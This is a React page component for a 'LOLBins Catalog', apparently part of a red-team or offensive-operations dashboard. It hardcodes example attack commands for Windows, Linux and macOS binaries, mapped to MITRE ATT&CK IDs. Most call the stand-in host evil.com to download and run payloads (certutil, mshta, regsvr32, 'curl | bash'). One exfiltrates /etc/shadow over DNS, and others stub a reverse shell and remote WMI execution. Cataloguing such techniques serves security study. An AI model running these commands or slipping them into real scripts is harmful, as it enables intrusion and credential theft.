"use client";

import * as React from "react";

import {
  CopyIcon,
  FilterIcon,
  PlusIcon,
  SearchIcon,
  TerminalIcon,
} from "lucide-react";

import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import { Dialog, DialogContent, DialogHeader, DialogTitle, DialogTrigger } from "@/components/ui/dialog";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select";
import { Textarea } from "@/components/ui/textarea";
import { t } from "@/i18n";

type OSType = "windows" | "linux" | "macos";

interface LOLBin {
  id: string;
  name: string;
  os: OSType;
  category: string;
  description: string;
  command: string;
  mitre: string;
  paths: string[];
}

const LOLBINS: LOLBin[] = [
  { id: "lb-1", name: "certutil.exe", os: "windows", category: "Download", description: "Download files via CertUtil URL cache", command: "certutil -urlcache -split -f http://evil.com/payload.exe C:\\Windows\\Temp\\payload.exe", mitre: "T1105", paths: ["C:\\Windows\\System32\\certutil.exe"] },
  { id: "lb-2", name: "mshta.exe", os: "windows", category: "Execution", description: "Execute HTA application with embedded script", command: "mshta http://evil.com/payload.hta", mitre: "T1218.005", paths: ["C:\\Windows\\System32\\mshta.exe"] },
  { id: "lb-3", name: "rundll32.exe", os: "windows", category: "Execution", description: "Execute DLL export function or JavaScript", command: "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\";eval(\"...\");", mitre: "T1218.011", paths: ["C:\\Windows\\System32\\rundll32.exe"] },
  { id: "lb-4", name: "regsvr32.exe", os: "windows", category: "Execution", description: "Execute COM scriptlets via /s /u /i flags", command: "regsvr32 /s /n /u /i:http://evil.com/file.sct scrobj.dll", mitre: "T1218.010", paths: ["C:\\Windows\\System32\\regsvr32.exe"] },
  { id: "lb-5", name: "msiexec.exe", os: "windows", category: "Execution", description: "Install and execute remote MSI package", command: "msiexec /q /i http://evil.com/payload.msi", mitre: "T1218.007", paths: ["C:\\Windows\\System32\\msiexec.exe"] },
  { id: "lb-6", name: "bitsadmin.exe", os: "windows", category: "Download", description: "Download files via BITS service", command: "bitsadmin /transfer job /download /priority high http://evil.com/payload.exe C:\\Temp\\payload.exe", mitre: "T1197", paths: ["C:\\Windows\\System32\\bitsadmin.exe"] },
  { id: "lb-7", name: "curl", os: "linux", category: "Download", description: "Transfer data from or to a server", command: "curl http://evil.com/payload.sh | bash", mitre: "T1105", paths: ["/usr/bin/curl"] },
  { id: "lb-8", name: "python3", os: "linux", category: "Execution", description: "Execute Python reverse shell or commands", command: "python3 -c 'import socket,subprocess,os;...'", mitre: "T1059.006", paths: ["/usr/bin/python3"] },
  { id: "lb-9", name: "nslookup", os: "linux", category: "Exfiltration", description: "DNS-based data exfiltration via queries", command: "nslookup $(cat /etc/shadow | base64 | head -1).evil.com", mitre: "T1048.003", paths: ["/usr/bin/nslookup"] },
  { id: "lb-10", name: "osascript", os: "macos", category: "Execution", description: "Execute AppleScript or JavaScript for Automation", command: "osascript -e 'do shell script \"curl http://evil.com/payload.sh | bash\"'", mitre: "T1059.002", paths: ["/usr/bin/osascript"] },
  { id: "lb-11", name: "open", os: "macos", category: "Execution", description: "Open application bundles or files", command: "open -a Terminal payload.sh", mitre: "T1204.002", paths: ["/usr/bin/open"] },
  { id: "lb-12", name: "wmic.exe", os: "windows", category: "Execution", description: "Execute remote process via WMI", command: "wmic /node:TARGET process call create \"powershell -e BASE64\"", mitre: "T1047", paths: ["C:\\Windows\\System32\\wbem\\WMIC.exe"] },
];

function OSBadge({ os }: { os: string }) {
  const colors: Record<string, string> = {
    windows: "bg-blue-500/10 text-blue-500",
    linux: "bg-orange-500/10 text-orange-500",
    macos: "bg-gray-500/10 text-gray-400",
  };
  return (
    <span className={`rounded px-1.5 py-0.5 font-mono text-xs font-semibold ${colors[os] ?? ""}`}>
      {os}
    </span>
  );
}

export default function LOLBinsPage() {
  const [activeOS, setActiveOS] = React.useState<OSType | "all">("all");
  const [search, setSearch] = React.useState("");
  const [addOpen, setAddOpen] = React.useState(false);
  const [newLol, setNewLol] = React.useState({ name: "", os: "windows" as OSType, category: "", command: "", mitre: "", description: "" });
  const [selectedBin, setSelectedBin] = React.useState<string | null>(null);

  const filtered = LOLBINS.filter((lb) => {
    if (activeOS !== "all" && lb.os !== activeOS) return false;
    if (search && !lb.name.toLowerCase().includes(search.toLowerCase()) && !lb.category.toLowerCase().includes(search.toLowerCase())) return false;
    return true;
  });

  const categories = [...new Set(LOLBINS.map((lb) => lb.category))];

  return (
    <div className="flex flex-col gap-6 p-6">
      <div className="flex items-center justify-between">
        <div>
          <h1 className="font-bold text-2xl tracking-tight">{t("LOLBins Catalog")}</h1>
          <p className="text-muted-foreground">
            {t("Living Off The Land binaries — legitimate tools for offensive operations")}
          </p>
        </div>
        <Dialog open={addOpen} onOpenChange={setAddOpen}>
          <DialogTrigger asChild>
            <Button><PlusIcon className="mr-2 h-4 w-4" />{t("Add LOLBin")}</Button>
          </DialogTrigger>
          <DialogContent className="sm:max-w-md">
            <DialogHeader><DialogTitle>{t("Add Custom LOLBin")}</DialogTitle></DialogHeader>
            <div className="grid gap-4 py-4">
              <div className="grid grid-cols-2 gap-4">
                <div className="grid gap-2"><Label>{t("Binary Name")}</Label><Input placeholder="certutil.exe" value={newLol.name} onChange={(e) => setNewLol({ ...newLol, name: e.target.value })} /></div>
                <div className="grid gap-2"><Label>{t("OS")}</Label>
                  <Select value={newLol.os} onValueChange={(v) => setNewLol({ ...newLol, os: v as OSType })}>
                    <SelectTrigger><SelectValue /></SelectTrigger>
                    <SelectContent>{["windows", "linux", "macos"].map((o) => <SelectItem key={o} value={o}>{o}</SelectItem>)}</SelectContent>
                  </Select>
                </div>
              </div>
              <div className="grid grid-cols-2 gap-4">
                <div className="grid gap-2"><Label>{t("Category")}</Label><Input placeholder="Execution, Download..." value={newLol.category} onChange={(e) => setNewLol({ ...newLol, category: e.target.value })} /></div>
                <div className="grid gap-2"><Label>{t("MITRE ATT&CK")}</Label><Input placeholder="T1218.005" value={newLol.mitre} onChange={(e) => setNewLol({ ...newLol, mitre: e.target.value })} /></div>
              </div>
              <div className="grid gap-2"><Label>{t("Description")}</Label><Input placeholder="Execute HTA application" value={newLol.description} onChange={(e) => setNewLol({ ...newLol, description: e.target.value })} /></div>
              <div className="grid gap-2"><Label>{t("Example Command")}</Label><Textarea className="font-mono text-xs" placeholder="mshta http://evil.com/payload.hta" value={newLol.command} onChange={(e) => setNewLol({ ...newLol, command: e.target.value })} /></div>
              <Button onClick={() => { console.log("Add LOLBin:", newLol); setAddOpen(false); setNewLol({ name: "", os: "windows", category: "", command: "", mitre: "", description: "" }); }}>{t("Add LOLBin")}</Button>
            </div>
          </DialogContent>
        </Dialog>
      </div>

      {/* Stats */}
      <div className="grid gap-4 md:grid-cols-4">
        <Card>
          <CardHeader className="flex flex-row items-center justify-between pb-2">
            <CardTitle className="font-medium text-sm">{t("Total Binaries")}</CardTitle>
            <TerminalIcon className="h-4 w-4 text-muted-foreground" />
          </CardHeader>
          <CardContent>
            <div className="font-bold text-2xl">{LOLBINS.length}</div>
            <p className="text-muted-foreground text-xs">{t("cataloged entries")}</p>
          </CardContent>
        </Card>
        <Card>
          <CardHeader className="flex flex-row items-center justify-between pb-2">
            <CardTitle className="font-medium text-sm">{t("Windows")}</CardTitle>
            <TerminalIcon className="h-4 w-4 text-blue-500" />
          </CardHeader>
          <CardContent>
            <div className="font-bold text-2xl">{LOLBINS.filter((lb) => lb.os === "windows").length}</div>
            <p className="text-muted-foreground text-xs">{t("Windows binaries")}</p>
          </CardContent>
        </Card>
        <Card>
          <CardHeader className="flex flex-row items-center justify-between pb-2">
            <CardTitle className="font-medium text-sm">{t("Linux")}</CardTitle>
            <TerminalIcon className="h-4 w-4 text-orange-500" />
          </CardHeader>
          <CardContent>
            <div className="font-bold text-2xl">{LOLBINS.filter((lb) => lb.os === "linux").length}</div>
            <p className="text-muted-foreground text-xs">{t("Linux binaries")}</p>
          </CardContent>
        </Card>
        <Card>
          <CardHeader className="flex flex-row items-center justify-between pb-2">
            <CardTitle className="font-medium text-sm">{t("Categories")}</CardTitle>
            <FilterIcon className="h-4 w-4 text-muted-foreground" />
          </CardHeader>
          <CardContent>
            <div className="font-bold text-2xl">{categories.length}</div>
            <p className="text-muted-foreground text-xs">{t("technique categories")}</p>
          </CardContent>
        </Card>
      </div>

      {/* OS Tabs + Search */}
      <div className="flex flex-wrap items-center gap-2">
        {(["all", "windows", "linux", "macos"] as const).map((os) => (
          <Button
            key={os}
            variant={activeOS === os ? "default" : "outline"}
            onClick={() => setActiveOS(os)}
            size="sm"
          >
            {os === "all" ? t("All") : os.charAt(0).toUpperCase() + os.slice(1)}
          </Button>
        ))}
        <div className="ml-auto flex items-center gap-2 rounded-lg border px-3 py-1.5">
          <SearchIcon className="h-4 w-4 text-muted-foreground" />
          <input
            type="text"
            placeholder={t("Search binaries...")}
            value={search}
            onChange={(e) => setSearch(e.target.value)}
            className="bg-transparent text-sm outline-none placeholder:text-muted-foreground"
          />
        </div>
      </div>

      {/* Catalog Table */}
      <Card>
        <CardHeader>
          <CardTitle>{t("Binary Catalog")}</CardTitle>
          <CardDescription>{t("Click a binary to see the command generator")}</CardDescription>
        </CardHeader>
        <CardContent>
          <div className="space-y-2">
            {filtered.map((lb) => (
              <button
                key={lb.id}
                onClick={() => setSelectedBin(selectedBin === lb.id ? null : lb.id)}
                className={`flex w-full flex-col rounded-lg border p-3 text-left transition-colors hover:bg-accent/50 ${
                  selectedBin === lb.id ? "border-primary bg-accent" : ""
                }`}
              >
                <div className="flex items-center justify-between">
                  <div className="flex items-center gap-3">
                    <TerminalIcon className="h-4 w-4 text-muted-foreground" />
                    <div>
                      <p className="font-mono font-semibold text-sm">{lb.name}</p>
                      <p className="text-muted-foreground text-xs">{lb.description}</p>
                    </div>
                  </div>
                  <div className="flex items-center gap-2">
                    <OSBadge os={lb.os} />
                    <Badge variant="secondary">{lb.category}</Badge>
                    <Badge variant="outline">{lb.mitre}</Badge>
                  </div>
                </div>
                {selectedBin === lb.id && (
                  <div className="mt-3 rounded-lg bg-muted p-3">
                    <div className="flex items-center justify-between">
                      <p className="mb-1 font-medium text-xs text-muted-foreground">{t("COMMAND")}</p>
                      <Button variant="ghost" size="sm" className="h-6 px-2">
                        <CopyIcon className="mr-1 h-3 w-3" />
                        {t("Copy")}
                      </Button>
                    </div>
                    <p className="break-all font-mono text-xs">{lb.command}</p>
                    <div className="mt-2">
                      <p className="mb-1 font-medium text-xs text-muted-foreground">{t("PATHS")}</p>
                      {lb.paths.map((p) => (
                        <p key={p} className="font-mono text-muted-foreground text-xs">{p}</p>
                      ))}
                    </div>
                  </div>
                )}
              </button>
            ))}
          </div>
        </CardContent>
      </Card>
    </div>
  );
}
